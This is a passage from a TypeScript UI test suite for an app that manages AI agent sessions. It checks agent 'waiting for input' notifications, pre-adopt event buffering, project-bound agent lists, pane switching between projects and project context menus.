    expect(tags.filter((t) => t !== null)).toEqual(["as agent1"]);
    expect(rows.find((r) => r.querySelector(".chappa-rail-runas"))!.querySelector(".chappa-rail-runas")!.getAttribute("title")).toBe(
      "runs as the local account agent1",
    );
    panelDispose(app);
  });

  it("awaiting_input → `agent-waiting` attention (rail ring, ACTIVE marker in place, center entry via the notify decision); the next send clears it, so does turn_started", async () => {
    const { api, root, app } = await mountedWithAgents([jsonTool(), dockerTool(3)]);
    spawnFor(api, [jsonTool(), dockerTool(3)]);
    // A tty agent with a plain badge: the agent-waiting row keeps its place after it.
    const badged = (await app.spawnAgent(3))!.term_id;
    await FLUSH();
    // A tty agent gets a terminal, never the tag.
    expect(root.querySelector(".chappa-rail-transport")).toBeNull();
    expect(phaseB(app).entries.get(badged)!.host.classList.contains("chappa-transcript-host")).toBe(false);
    const resp = await app.spawnAgent(7);
    await FLUSH();
    const id = resp!.term_id;
    const internals = phaseB(app);
    // Badge the tty agent (it is hidden: the json agent is active).
    internals.applyBell({ event: "term://bell", term_id: badged, seq: 1 });
    // Events land in the transcript; awaiting_input flips the row.
    internals.windowFocused = false;
    const centerBefore = internals.center.entries.length;
    internals.applyAgentEvent(ev(id, 1, "turn_started", { model: "opus" }));
    internals.applyAgentEvent(ev(id, 2, "text", { text: "4" }));
    internals.applyAgentEvent(ev(id, 3, "usage", { input_tokens: 12000, output_tokens: 3, context_pct: 6.1 }));
    internals.applyAgentEvent(ev(id, 4, "turn_ended", {}));
    internals.applyAgentEvent(ev(id, 5, "awaiting_input", { after: "result" }));
    const host = internals.entries.get(id)!.host;
    expect(host.querySelector(".chappa-transcript-sep")?.textContent).toBe("turn 1 · opus");
    expect(host.querySelector(".chappa-transcript-text")?.textContent).toBe("4");
    expect(host.querySelector(".chappa-transcript-usage")?.textContent).toBe("in 12.0k · out 3 · ctx 6.1%");
    expect(host.querySelector<HTMLElement>(".chappa-transcript-waiting")!.style.display).not.toBe("none");
    const row = [...root.querySelectorAll<HTMLElement>(".chappa-rail-item")].find((r) => r.querySelector(".chappa-rail-transport"))!;
    expect(row.classList.contains("attention")).toBe(true);
    expect(row.dataset.attention).toBe("agent-waiting");
    expect(internals.entries.get(id)!.attention).toBe("agent-waiting");
    // ACTIVE: attention does not re-sort; both rows keep their stable
    // order and carry their own tier.
    const active = internals.collectActiveRows();
    expect(active.map((r) => [r.termId, r.attention])).toEqual([
      [badged, "badge"],
      [id, "agent-waiting"],
    ]);
    const activeRows = root.querySelectorAll<HTMLElement>(".chappa-active-row");
    expect(activeRows[1].dataset.attention).toBe("agent-waiting");
    expect(activeRows[1].querySelector(".chappa-active-attention")?.textContent).toBe("⌨");
    // The notification center recorded it through the SAME notify decision
    // (window unfocused → badge + toast path), attributed to the agent.
    expect(internals.center.entries.length).toBe(centerBefore + 1);
    expect(internals.center.entries[0].termId).toBe(id);
    expect(internals.center.entries[0].body).toBe("waiting for your input");
    expect(internals.center.entries[0].waiting).toBe(true);
    // Sending from the box clears the ring at once (before any turn_started).
    const input = host.querySelector<HTMLTextAreaElement>(".chappa-transcript-input")!;
    input.value = "thanks";
    input.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
    await FLUSH();
    expect(internals.entries.get(id)!.attention).toBeNull();
    // Answered: its "waiting for your input" entry is no longer true.
    expect(internals.center.entries.some((e) => e.termId === id && e.waiting)).toBe(false);
    // The typed tier is gone; what remains is the ordinary notify badge the
    // decision function set (window unfocused), which activation clears —
    // the existing machinery, untouched.
    expect(internals.collectActiveRows().find((r) => r.termId === id)?.attention).toBe("badge");
    expect(host.querySelector<HTMLElement>(".chappa-transcript-waiting")!.style.display).toBe("none");
    // An MCP send we never saw: the CLI's turn_started clears it too.
    internals.applyAgentEvent(ev(id, 6, "awaiting_input", {}));
    expect(internals.entries.get(id)!.attention).toBe("agent-waiting");
    internals.applyAgentEvent(ev(id, 7, "turn_started", {}));
    expect(internals.entries.get(id)!.attention).toBeNull();
    // The rail re-rendered: the fresh row carries no agent-waiting ring.
    const fresh = [...root.querySelectorAll<HTMLElement>(".chappa-rail-item")].find((r) => r.querySelector(".chappa-rail-transport"))!;
    expect(fresh.dataset.attention).toBeUndefined();
    // Duplicate seq (replay + live) renders once.
    internals.applyAgentEvent(ev(id, 7, "turn_started", {}));
    expect(host.querySelectorAll(".chappa-transcript-sep").length).toBe(2);
    panelDispose(app);
  });
  it("review fix: events for an id not yet adopted are buffered and replayed after adopt; the spawn response's awaiting_input badges through the SAME notify path", async () => {
    const { api, root, app } = await mountedWithAgents([jsonTool()]);
    const internals = phaseB(app);
    internals.windowFocused = false;
    const centerBefore = internals.center.entries.length;
    // The Rust side emits from the first line — BEFORE the spawn response
    // resolves. The stub delivers three events for the id it is about to
    // answer with, then answers.
    let next = 950;
    (api.spawnAgent as ReturnType<typeof vi.fn>).mockImplementation(async (req: ipc.SpawnAgentRequestDto) => {
      const id = next++;
      internals.applyAgentEvent(ev(id, 1, "turn_started", { model: "opus" }));
      internals.applyAgentEvent(ev(id, 2, "text", { text: "early" }));
      internals.applyAgentEvent(ev(id, 3, "awaiting_input", { after: "result" }));
      expect(internals.pendingAgentEvents.get(id)?.length).toBe(3);
      const resp = fakeSpawnResponse(id, req);
      return { ...resp, name: "claude json", container: undefined, agent: { ...resp.agent, transport: "json", tool_type: "claude", runtime: { kind: "host" } } };
    });
    const resp = await app.spawnAgent(7);
    await FLUSH();
    const id = resp!.term_id;
    expect(internals.pendingAgentEvents.has(id)).toBe(false);
    const host = internals.entries.get(id)!.host;
    // The buffered history rendered (in order, once) — the transcript held
    // it through its own replay, then merged.
    expect(host.querySelector(".chappa-transcript-sep")?.textContent).toBe("turn 1 · opus");
    expect(host.querySelector(".chappa-transcript-text")?.textContent).toBe("early");
    expect(host.querySelectorAll("[data-seq]").length).toBe(2);
    // The replayed awaiting_input went through the normal path: ring + center.
    expect(internals.entries.get(id)!.attention).toBe("agent-waiting");
    const row = [...root.querySelectorAll<HTMLElement>(".chappa-rail-item")].find((r) => r.querySelector(".chappa-rail-transport"))!;
    expect(row.dataset.attention).toBe("agent-waiting");
    expect(internals.center.entries.length).toBe(centerBefore + 1);
    expect(internals.center.entries[0].termId).toBe(id);
    // A duplicate live delivery of the buffered seq renders nothing new.
    internals.applyAgentEvent(ev(id, 2, "text", { text: "early" }));
    expect(host.querySelectorAll(".chappa-transcript-text").length).toBe(1);

    // adopt() with `awaiting_input: true` in the spawn response (an agent
    // that was already waiting) runs the same decision: badge + center.
    (api.spawnAgent as ReturnType<typeof vi.fn>).mockImplementation(async (req: ipc.SpawnAgentRequestDto) => {
      const resp = fakeSpawnResponse(next++, req);
      return { ...resp, name: "claude json", container: undefined, agent: { ...resp.agent, transport: "json", tool_type: "claude", runtime: { kind: "host" }, awaiting_input: true } };
    });
    const second = (await app.spawnAgent(7))!.term_id;
    await FLUSH();
    expect(internals.entries.get(second)!.attention).toBe("agent-waiting");
    expect(internals.center.entries.length).toBe(centerBefore + 2);
    expect(internals.center.entries[0].termId).toBe(second);
    // The same fact arriving again as a live event is idempotent (no
    // second center entry) — and turn_started clears through the reducer.
    internals.applyAgentEvent(ev(second, 1, "awaiting_input", {}));
    expect(internals.center.entries.length).toBe(centerBefore + 2);
    internals.applyAgentEvent(ev(second, 2, "turn_started", {}));
    expect(internals.entries.get(second)!.attention).toBeNull();
    panelDispose(app);
  });

  it("review fix: a dead entry is never `agent-waiting` — the status reducer drops the tier, setAgentWaiting refuses, the buffer is bounded", async () => {
    const { api, app } = await mountedWithAgents([jsonTool()]);
    spawnFor(api, [jsonTool()]);
    const internals = phaseB(app);
    const id = (await app.spawnAgent(7))!.term_id;
    await FLUSH();
    internals.applyAgentEvent(ev(id, 1, "awaiting_input", {}));
    expect(internals.entries.get(id)!.attention).toBe("agent-waiting");
    expect(internals.collectActiveRows().find((r) => r.termId === id)?.attention).toBe("agent-waiting");
    // The child exits: the reducer clears the tier with the status.
    const entry = internals.entries.get(id)!;
    const dead = railReducer(entry, { type: "status", status: "exited", exitCode: 1 });
    expect(dead.attention).toBeNull();
    internals.entries.set(id, dead);
    expect(internals.setAgentWaiting(id, true)).toBe(false);
    expect(internals.entries.get(id)!.attention).toBeNull();
    expect(railReducer(dead, { type: "attention", attention: "agent-waiting" }).attention).toBeNull();
    // A live entry takes the tier; activation does NOT clear it (it clears
    // on the next send / turn_started, not on a click).
    const alive = railReducer(entry, { type: "attention", attention: "agent-waiting" });
    expect(railReducer(alive, { type: "activate" }).attention).toBe("agent-waiting");
    // The pre-adopt buffer is bounded per id and across ids.
    for (let i = 0; i < PRE_ADOPT_EVENTS_PER_ID + 10; i++) internals.applyAgentEvent(ev(5000, i + 1, "text", { text: String(i) }));
    expect(internals.pendingAgentEvents.get(5000)!.length).toBe(PRE_ADOPT_EVENTS_PER_ID);
    expect(internals.pendingAgentEvents.get(5000)![0].seq).toBe(11);
    for (let k = 1; k <= PRE_ADOPT_EVENT_IDS_MAX; k++) internals.applyAgentEvent(ev(6000 + k, 1, "text", {}));
    expect(internals.pendingAgentEvents.size).toBe(PRE_ADOPT_EVENT_IDS_MAX);
    expect(internals.pendingAgentEvents.has(5000)).toBe(false);
    panelDispose(app);
  });
});

// --- project AGENTS section ----------------------------------------

describe("App project AGENTS section", () => {
  /** Two stored projects so a switch away (the "closing the project
   *  (switching away)") is drivable. */
  const PROJECTS: ipc.ProjectInfoDto[] = [
    { id: 1, name: "chappa-ai", path: "/p/chappa-ai", icon: null, notificationLevel: null },
    { id: 2, name: "dev", path: "/p/dev", icon: null, notificationLevel: null },
  ];

  function toolsApi(tools: ipc.AgentToolDto[]): AgentToolsApi {
    return {
      listAgentTools: vi.fn(async () => ({ tools: tools.map((t) => ({ ...t })), machine_mode_types: ["claude", "opencode"] as const })),
      upsertAgentTool: vi.fn(async (t) => t),
      deleteAgentTool: vi.fn(async () => {}),
      parseAgentCommand: vi.fn(async () => ({ tool: emptyAgentTool(), docker_detected: false, warnings: [] })),
    };
  }

  async function mountedWithProjects() {
    const { api } = projectApi({ projects: PROJECTS });
    // A fresh open per project (no yml commands): the AGENTS subsection is
    // the interesting surface, not COMMANDS.
    api.openProject = vi.fn(async (id: number) => ({
      project: PROJECTS.find((p) => p.id === id)!,
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: [],
    }));
    const store = new AgentToolsStore(toolsApi([dockerTool(3)]));
    await store.load();
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true });
    await app.mount();
    await app.newShell(); // blank start: the workspace "shell" row
    return { api, root, app };
  }

  const agentsSection = (root: HTMLElement): HTMLElement =>
    root.querySelector<HTMLElement>(".chappa-project-section .chappa-project-agents")!;
  const agentRows = (root: HTMLElement): HTMLElement[] => [
    ...root.querySelectorAll<HTMLElement>(".chappa-project-agents .chappa-rail-item"),
  ];
  /** The workspace rows: the TERMINALS list (shells) then the workspace
   *  AGENTS list, in DOM order. */
  const railRows = (root: HTMLElement): HTMLElement[] => [
    ...root.querySelectorAll<HTMLElement>(
      ".chappa-rail-list .chappa-rail-item, .chappa-workspace-agent-list .chappa-rail-item",
    ),
  ];

  it("a bound agent renders under its open project with the N/M count and is absent from the workspace list", async () => {
    const { root, app } = await mountedWithProjects();
    await app.openProject(1);
    await FLUSH();
    const resp = await app.spawnAgent(3, 1);
    await FLUSH();
    const agentId = resp!.term_id;

    // The section: the AGENTS header, the running/total count, and the
    // bound row — which is NOT in the workspace rail (no double render).
    const section = agentsSection(root);
    expect(section.querySelector(".chappa-subsection-label")?.textContent).toBe("AGENTS");
    expect(section.querySelector(".chappa-subsection-count")?.textContent).toBe("1/1");
    const rows = agentRows(root);
    expect(rows.length).toBe(1);
    const row = rows[0];
    expect(row.classList.contains("agent")).toBe(true);
    expect(row.querySelector(".chappa-rail-name")?.textContent).toBe("worker");
    expect(row.querySelector(".chappa-rail-model")?.textContent).toBe("model-fast");
    expect(railRows(root).map((r) => r.querySelector(".chappa-rail-name")?.textContent)).toEqual(["shell"]);

    // Section order: AGENTS sits between TERMINALS and SCRATCHPADS (i.e.
    // after COMMANDS), in the expanded project's section only.
    const sec = root.querySelector<HTMLElement>(".chappa-project-section")!;
    const idx = (cls: string): number => [...sec.children].findIndex((c) => c.classList.contains(cls));
    expect(idx("chappa-project-terms")).toBeLessThan(idx("chappa-project-agents"));
    expect(idx("chappa-project-processes")).toBeLessThan(idx("chappa-project-agents"));
    expect(idx("chappa-project-agents")).toBeLessThan(idx("chappa-scratchpads"));

    // Counts live-update on the same events that repaint the rows: the
    // agent exits → N drops, M holds, and the row repaints with the code.
    const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
    entries.set(agentId, railReducer(entries.get(agentId)!, { type: "status", status: "exited", exitCode: 3 }));
    (app as unknown as { renderRail: () => void }).renderRail();
    expect(section.querySelector(".chappa-subsection-count")?.textContent).toBe("0/1");
    const freshRow = agentRows(root)[0];
    expect(freshRow.querySelector(".chappa-exit-code")?.textContent).toBe("3");

    // Click = focus its panel (the shared row's behaviour).
    freshRow.click();
    expect(freshRow.classList.contains("active")).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("switching away returns the bound row to the workspace list; switching back restores it", async () => {
    const { root, app } = await mountedWithProjects();
    await app.openProject(1);
    await FLUSH();
    await app.spawnAgent(3, 1);
    await FLUSH();
    expect(agentRows(root).length).toBe(1);
    expect(railRows(root).some((r) => r.classList.contains("agent"))).toBe(false);

    // Switch away (the "closing the project (switching away)"): the
    // section hides with the rest of project 1's UI — and the row must not
    // vanish from the rail, it falls back to the workspace list.
    await app.openProject(2);
    await FLUSH();
    expect(root.querySelector<HTMLElement>(".chappa-project-section")!.style.display).toBe("block");
    // The expanded project is now dev: ITS section shows the 0/0 header +
    // spawner with zero rows.
    expect(agentsSection(root).querySelector(".chappa-subsection-label")?.textContent).toBe("AGENTS");
    expect(agentsSection(root).querySelector(".chappa-subsection-count")?.textContent).toBe("0/0");
    expect(agentRows(root).length).toBe(0);
    const names = railRows(root).map((r) => r.querySelector(".chappa-rail-name")?.textContent);
    expect(names).toContain("worker");
    expect(names).toContain("shell");

    // Switch back: the row goes home under project 1's AGENTS.
    await app.openProject(1);
    await FLUSH();
    expect(agentRows(root).length).toBe(1);
    expect(agentRows(root)[0].querySelector(".chappa-rail-name")?.textContent).toBe("worker");
    expect(railRows(root).some((r) => r.classList.contains("agent"))).toBe(false);
    expect(agentsSection(root).querySelector(".chappa-subsection-count")?.textContent).toBe("1/1");
    panelDispose(app);
    root.remove();
  });

  it("an agent of a never-opened project stays in the workspace list", async () => {
    const { root, app } = await mountedWithProjects();
    await app.openProject(1);
    await FLUSH();
    // Spawn into project 99 — a binding that names a project the app never
    // opened: no AGENTS section exists for it, so the row stays in the
    // workspace rail.
    await app.spawnAgent(3, 99);
    await FLUSH();
    const names = railRows(root).map((r) => r.querySelector(".chappa-rail-name")?.textContent);
    expect(names).toContain("worker");
    expect(names).toContain("shell");
    expect(agentRows(root).length).toBe(0);
    // The workspace row wears its project's badge (the id fallback here:
    // project 99 is not a stored project, so the letters derive from it).
    const worker = railRows(root).find((r) => r.querySelector(".chappa-rail-name")?.textContent === "worker")!;
    const badge = worker.querySelector<HTMLElement>(".chappa-rail-project")!;
    expect(badge.classList.contains("chappa-project-badge")).toBe(true);
    expect(badge.title).toBe("project 99");
    expect(badge.textContent).toBe("P9");
    expect(agentsSection(root).querySelector(".chappa-subsection-count")?.textContent).toBe("0/0");
    // The binding is still remembered on the entry (attribution untouched).
    const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
    const agent = [...entries.values()].find((e) => e.kind === "agent")!;
    expect(agent.agent?.projectId).toBe(99);
    panelDispose(app);
    root.remove();
  });

  it("the section spawner spawns with THAT project's id; the workspace spawner adds an unbound workspace agent", async () => {
    const { api, root, app } = await mountedWithProjects();
    await app.openProject(1);
    await FLUSH();

    // The section's own New agent: the same affordance, pick spawns with
    // the section's project id.
    const spawner = agentsSection(root).querySelector<HTMLButtonElement>(".chappa-new-agent")!;
    expect(spawner.textContent).toBe("＋");
    spawner.click();
    const sectionMenu = agentsSection(root).querySelector<HTMLElement>(".chappa-new-agent-menu")!;
    expect(sectionMenu.style.display).toBe("block");
    expect(sectionMenu.querySelector(".chappa-new-agent-option")?.textContent).toBe("worker · model-fast");
    sectionMenu.querySelector<HTMLButtonElement>(".chappa-new-agent-option")!.click();
    await FLUSH();
    expect(api.spawnAgent).toHaveBeenCalledTimes(1);
    const req = (api.spawnAgent as ReturnType<typeof vi.fn>).mock.calls[0][0] as ipc.SpawnAgentRequestDto;
    expect(req.agent_tool_id).toBe(3);
    expect(req.project_id).toBe(1);
    // The spawn listed under the section with the count.
    expect(agentRows(root).length).toBe(1);
    expect(agentsSection(root).querySelector(".chappa-subsection-count")?.textContent).toBe("1/1");

    // One New agent menu at a time: opening the workspace spawner's menu
    // closes the section's.
    const wsSpawner = root.querySelector<HTMLButtonElement>(".chappa-workspace-agents .chappa-new-agent")!;
    wsSpawner.click();
    expect(agentsSection(root).querySelector<HTMLElement>(".chappa-new-agent-menu")!.style.display).toBe("none");
    const wsMenu = root.querySelector<HTMLElement>(".chappa-workspace-agents .chappa-new-agent-menu")!;
    expect(wsMenu.style.display).toBe("block");
    // The workspace spawner adds a WORKSPACE agent: no project, even with
    // one expanded — it must not land in whichever project is open.
    wsMenu.querySelector<HTMLButtonElement>(".chappa-new-agent-option")!.click();
    await FLUSH();
    const req2 = (api.spawnAgent as ReturnType<typeof vi.fn>).mock.calls[1][0] as ipc.SpawnAgentRequestDto;
    expect(req2.agent_tool_id).toBe(3);
    expect(req2.project_id ?? null).toBeNull();
    // The section keeps only its own agent; the new one sits in the
    // workspace AGENTS list, unbound.
    expect(agentRows(root).length).toBe(1);
    expect(agentsSection(root).querySelector(".chappa-subsection-count")?.textContent).toBe("1/1");
    const wsAgents = root.querySelectorAll<HTMLElement>(".chappa-workspace-agent-list .chappa-rail-item");
    expect(wsAgents.length).toBe(1);
    const entries = (app as unknown as { entries: Map<number, RailEntry> }).entries;
    const unbound = [...entries.values()].filter((e) => e.kind === "agent" && e.agent?.projectId === null);
    expect(unbound.length).toBe(1);
    // And it is the pane in front, so the switcher names the workspace.
    expect(root.querySelector(".chappa-project-switcher")?.textContent).toBe("Workspace");
    panelDispose(app);
    root.remove();
  });

  it("0/0 still renders the header + spawner and no rows (no empty-state text)", async () => {
    const { root, app } = await mountedWithProjects();
    await app.openProject(1);
    await FLUSH();
    const section = agentsSection(root);
    expect(section.querySelector(".chappa-subsection-label")?.textContent).toBe("AGENTS");
    expect(section.querySelector(".chappa-subsection-count")?.textContent).toBe("0/0");
    // The spawner is live at 0/0 — discoverability is the point.
    const spawner = section.querySelector<HTMLButtonElement>(".chappa-new-agent")!;
    expect(spawner.textContent).toBe("＋");
    spawner.click();
    expect(section.querySelector<HTMLElement>(".chappa-new-agent-menu")!.style.display).toBe("block");
    // Zero rows under the header, and no empty-state text.
    const list = section.querySelector<HTMLElement>(".chappa-project-term-list")!;
    expect(list.querySelectorAll(".chappa-rail-item").length).toBe(0);
    expect(list.textContent).toBe("");
    panelDispose(app);
    root.remove();
  });

  it("badge/attention markers still appear on the project-section row", async () => {
    const { root, app } = await mountedWithProjects();
    await app.openProject(1);
    await FLUSH();
    const resp = await app.spawnAgent(3, 1);
    await FLUSH();
    const agentId = resp!.term_id;
    // The badge rule: shown while HIDDEN — activate the mount shell
    // so the agent is not the active panel.
    app.activate(900);
    (app as unknown as { applyBell: (p: ipc.TerminalEventDto) => void }).applyBell({
      event: "term://bell",
      term_id: agentId,
      seq: 1,
    });
    let row = agentRows(root)[0];
    expect(row.querySelector(".chappa-rail-bell")).not.toBeNull();
    // The bridge fault's attention ring lands on the section row
    // too.
    (app as unknown as { applyBridge: (p: ipc.AgentBridgeEvent) => void }).applyBridge({
      event: "agent://bridge",
      term_id: agentId,
      id: agentId,
      bridge: "stale",
      container: { status: "running", started_at: null, uptime_s: 5 },
    });
    row = agentRows(root)[0];
    expect(row.classList.contains("attention")).toBe(true);
    expect(row.dataset.bridge).toBe("stale");
    // The rest of the workspace row's anatomy rides along verbatim (model
    // tag, container dot).
    expect(row.querySelector(".chappa-rail-model")?.textContent).toBe("model-fast");
    expect(row.querySelector(".chappa-rail-container")).not.toBeNull();
    // No copy of the row in the workspace rail (single render).
    expect(railRows(root).some((r) => r.classList.contains("agent"))).toBe(false);
    panelDispose(app);
    root.remove();
  });
});

// --- the pane follows the project ----------------------------------

describe("App project switch: the pane follows the project", () => {
  const PROJECTS: ipc.ProjectInfoDto[] = [
    { id: 1, name: "alpha", path: "/p/alpha", icon: null, notificationLevel: null },
    { id: 2, name: "beta", path: "/p/beta", icon: null, notificationLevel: null },
  ];

  /** Two projects with no commands, an agent tool, and the workspace mount
   *  shell (900) on screen. */
  async function twoProjects() {
    const { api } = projectApi({ projects: PROJECTS });
    api.openProject = vi.fn(async (id: number) => ({
      project: PROJECTS.find((p) => p.id === id)!,
      trustPending: false,
      trustPrompt: null,
      trustHash: "h",
      processes: [],
    }));
    const store = new AgentToolsStore({
      listAgentTools: vi.fn(async () => ({ tools: [dockerTool(3)], machine_mode_types: ["claude", "opencode"] as const })),
      upsertAgentTool: vi.fn(async (t) => t),
      deleteAgentTool: vi.fn(async () => {}),
      parseAgentCommand: vi.fn(async () => ({ tool: emptyAgentTool(), docker_detected: false, warnings: [] })),
    });
    await store.load();
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, settings: stubSettings().store, agentTools: store, confirm: async () => true });
    await app.mount();
    await app.newShell(); // the workspace shell (900)
    return { api, root, app };
  }

  type Peek = {
    activeId: number | null;
    entries: Map<number, RailEntry>;
    dropEntry: (id: number, closeViaPanel?: boolean) => void;
  };
  const peek = (app: App): Peek => app as unknown as Peek;
  const switcherText = (root: HTMLElement): string | null | undefined =>
    root.querySelector(".chappa-project-switcher")?.textContent;
  const emptyState = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-stack-empty")!;
  /** Switch by clicking the project's chip in the selection bar (an idle
   *  project has no row on the rail to click). */
  const switchTo = (root: HTMLElement, name: string): void => {
    const id = PROJECTS.find((p) => p.name === name)!.id;
    click(root.querySelector<HTMLElement>(`.chappa-badge-bar-item[data-id="${id}"]`)!);
  };
  /** Whether keyboard focus sits inside terminal `id`'s pane. */
  const focusIn = (app: App, id: number): boolean => {
    const focused = document.activeElement;
    return focused !== null && peek(app).entries.get(id)!.host.contains(focused);
  };
  const spawn = async (app: App, projectId: number): Promise<number> => {
    const id = (await app.spawnAgent(3, projectId))!.term_id;
    await FLUSH();
    return id;
  };

  it("a project with nothing to show takes the other project's agent off screen and out of focus", async () => {
    const { root, app } = await twoProjects();
    await app.openProject(1);
    await FLUSH();
    const agent = await spawn(app, 1);
    expect(peek(app).activeId).toBe(agent);
    peek(app).entries.get(agent)!.panel.focusInput();
    expect(focusIn(app, agent)).toBe(true);

    await app.openProject(2);
    await FLUSH();
    expect(switcherText(root)).toBe("beta");
    expect(peek(app).activeId).toBeNull();
    expect(peek(app).entries.get(agent)!.host.classList.contains("active")).toBe(false);
    expect(focusIn(app, agent)).toBe(false);
    // The neutral view names the project and asks for a pick.
    expect(emptyState(root).hidden).toBe(false);
    expect(emptyState(root).textContent).toContain("beta");
    panelDispose(app);
    root.remove();
  });

  it("switching back and forth shows each project's remembered pane, not its newest", async () => {
    const { root, app } = await twoProjects();
    await app.openProject(1);
    await FLUSH();
    const first = await spawn(app, 1);
    const second = await spawn(app, 1);
    app.activate(first); // remembered: the first agent, though the second is newer
    await app.openProject(2);
    await FLUSH();
    const other = await spawn(app, 2);

    switchTo(root, "alpha");
    expect(switcherText(root)).toBe("alpha");
    expect(peek(app).activeId).toBe(first);
    expect(focusIn(app, other)).toBe(false);

    switchTo(root, "beta");
    expect(peek(app).activeId).toBe(other);
    expect(focusIn(app, first)).toBe(false);

    app.activate(second);
    // Activating a pane of the collapsed project brought it forward.
    expect(switcherText(root)).toBe("alpha");
    switchTo(root, "beta");
    switchTo(root, "alpha");
    expect(peek(app).activeId).toBe(second);
    expect(emptyState(root).hidden).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("a closed remembered pane falls back to the project's top running agent", async () => {
    const { root, app } = await twoProjects();
    await app.openProject(1);
    await FLUSH();
    const top = await spawn(app, 1);
    await spawn(app, 1);
    const remembered = await spawn(app, 1);
    expect(peek(app).activeId).toBe(remembered);
    await app.openProject(2);
    await FLUSH();
    // The remembered agent goes while its project is in the background.
    peek(app).dropEntry(remembered, false);

    switchTo(root, "alpha");
    // The first running row in the AGENTS list, not the newest one.
    expect(peek(app).activeId).toBe(top);
    expect(focusIn(app, top)).toBe(true);
    panelDispose(app);
    root.remove();
  });

  it("with no remembered pane and no running agent the project shows nothing", async () => {
    const { root, app } = await twoProjects();
    await app.openProject(1);
    await FLUSH();
    const agent = await spawn(app, 1);
    const entries = peek(app).entries;
    entries.set(agent, railReducer(entries.get(agent)!, { type: "status", status: "exited", exitCode: 0 }));
    await app.openProject(2);
    await FLUSH();
    peek(app).dropEntry(agent, false);
    const late = await spawn(app, 2);
    entries.set(late, railReducer(entries.get(late)!, { type: "status", status: "exited", exitCode: 0 }));

    switchTo(root, "alpha");
    expect(peek(app).activeId).toBeNull();
    expect(focusIn(app, late)).toBe(false);
    expect(emptyState(root).hidden).toBe(false);
    expect(emptyState(root).textContent).toContain("alpha");
    // An exited pane that still exists is still the remembered one.
    switchTo(root, "beta");
    expect(peek(app).activeId).toBe(late);
    panelDispose(app);
    root.remove();
  });

  it("a workspace pane on screen stays when the project has nothing of its own", async () => {
    const { root, app } = await twoProjects();
    expect(peek(app).activeId).toBe(900);
    await app.openProject(1);
    await FLUSH();
    expect(peek(app).activeId).toBe(900);
    await app.openProject(2);
    await FLUSH();
    expect(peek(app).activeId).toBe(900);
    expect(emptyState(root).hidden).toBe(true);
    expect(switcherText(root)).toBe("Workspace");
    // Bringing a project's own pane forward names that project again.
    const agent = await spawn(app, 2);
    expect(peek(app).activeId).toBe(agent);
    expect(switcherText(root)).toBe("beta");
    panelDispose(app);
    root.remove();
  });

  it("a project's remembered pane replaces a workspace pane, which the workspace keeps", async () => {
    const { root, app } = await twoProjects();
    await app.openProject(1);
    await FLUSH();
    const agent = await spawn(app, 1);
    app.activate(900); // the workspace shell, while alpha is expanded
    // The header names whose pane is in front: the workspace's, not alpha's.
    expect(switcherText(root)).toBe("Workspace");
    await app.openProject(2);
    await FLUSH();
    expect(peek(app).activeId).toBe(900);
    expect(switcherText(root)).toBe("Workspace");
    switchTo(root, "alpha");
    expect(peek(app).activeId).toBe(agent);
    expect(switcherText(root)).toBe("alpha");
    // Collapsing to the workspace overview brings the workspace's pane back.
    app.collapseProject();
    expect(switcherText(root)).toBe("Project…");
    expect(peek(app).activeId).toBe(900);
    expect(focusIn(app, agent)).toBe(false);
    panelDispose(app);
    root.remove();
  });

  it("focusing another project's agent from the workspace list expands that project", async () => {
    const { root, app } = await twoProjects();
    await app.openProject(1);
    await FLUSH();
    const agent = await spawn(app, 1);
    await app.openProject(2);
    await FLUSH();
    // Alpha is collapsed: its agent is listed with the workspace's.
    const row = [...root.querySelectorAll<HTMLElement>(".chappa-workspace-agent-list .chappa-rail-item")].find(
      (r) => r.querySelector(".chappa-rail-name")?.textContent === "worker",
    )!;
    row.click();
    expect(peek(app).activeId).toBe(agent);
    expect(switcherText(root)).toBe("alpha");
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("alpha");
    panelDispose(app);
    root.remove();
  });

  it("an open page stays; its back arrow returns to the switched-to project's pane", async () => {
    const { root, app } = await twoProjects();
    await app.openProject(1);
    await FLUSH();
    const alphaAgent = await spawn(app, 1);
    await app.openProject(2);
    await FLUSH();
    await spawn(app, 2);
    app.openDashboard();
    switchTo(root, "alpha");
    expect(root.querySelector(".chappa-dashboard-open")?.classList.contains("open")).toBe(true);
    expect(peek(app).activeId).toBeNull();
    app.closeDashboard();
    expect(peek(app).activeId).toBe(alphaAgent);
    expect(switcherText(root)).toBe("alpha");
    panelDispose(app);
    root.remove();
  });
});

// --- Edit-project pane + project context menu --------------------
//
// Every project gets an Edit-project pane
// (full-window chrome) (full-window chrome), with entry points on the
// expanded header and collapsed summary rows, and moves the interim sync and
// rail notification picker into it.

const ctxItems = (root: HTMLElement): HTMLButtonElement[] => [
  ...root.querySelectorAll<HTMLButtonElement>(".chappa-project-ctx .chappa-row-menu-item"),
];

describe("App edit-project pane + project context menu", () => {
  it("right-clicks the expanded HEADER for Edit project… / Close project / Remove project…", async () => {
    const { root, app } = await openedProject();
    const menu = root.querySelector<HTMLElement>(".chappa-project-ctx")!;
    expect(menu.style.display).toBe("none");
    contextMenu(root.querySelector<HTMLElement>(".chappa-project-header")!);
    expect(menu.style.display).toBe("block");
    expect(ctxItems(root).map((i) => i.textContent)).toEqual([
      "Edit project…",
      "Close project",
      "Remove project…",
    ]);
    panelDispose(app);
    root.remove();
  });

  it("right-clicks a collapsed SUMMARY row for the same three entries", async () => {
    const { root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    await app.openProject(2); // project 1 collapses
    await FLUSH();
    const summary = summaries(root)[0];
    expect(summary).not.toBeNull();
    const menu = root.querySelector<HTMLElement>(".chappa-project-ctx")!;
    expect(menu.style.display).toBe("none");
    contextMenu(summary);
    expect(menu.style.display).toBe("block");
    expect(ctxItems(root).map((i) => i.textContent)).toEqual([
      "Edit project…",
      "Close project",
      "Remove project…",
    ]);
    panelDispose(app);
    root.remove();
  });

  it("Edit project… opens the pane with the right values", async () => {
    const { root, app } = await openedProject();
